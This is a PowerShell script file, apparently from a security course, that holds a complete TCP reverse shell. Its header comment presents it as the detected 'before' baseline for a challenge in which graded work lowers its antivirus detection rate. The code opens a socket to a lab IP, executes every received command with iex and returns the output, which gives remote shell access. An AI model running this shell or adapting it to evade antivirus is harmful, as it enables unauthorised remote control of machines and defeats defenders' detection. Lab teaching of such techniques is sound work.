# =====================================================================
# C2 BASELINE REFERENCE - DETECTED SCRIPT (provided by the course brief)
# ---------------------------------------------------------------------
# This is the unmodified PowerShell TCP reverse shell given in the
# Challenge 2 instructions. As of 10 September 2026 it was flagged by
# 29 antivirus engines on VirusTotal, including Microsoft Defender on
# Windows 11.
#
# It is kept here ONLY as the measurement baseline: the "before" sample
# whose detection rate the graded work is compared against. Do not run
# it outside the isolated host-only lab described in ../lab/lab_setup.md.
# Replace the IP and port with your own lab listener values.
# =====================================================================

$client = New-Object System.Net.Sockets.TCPClient('192.168.0.143',7891)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535 | % {0}
while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte, 0, $sendbyte.Length)
    $stream.Flush()
}
$client.Close()
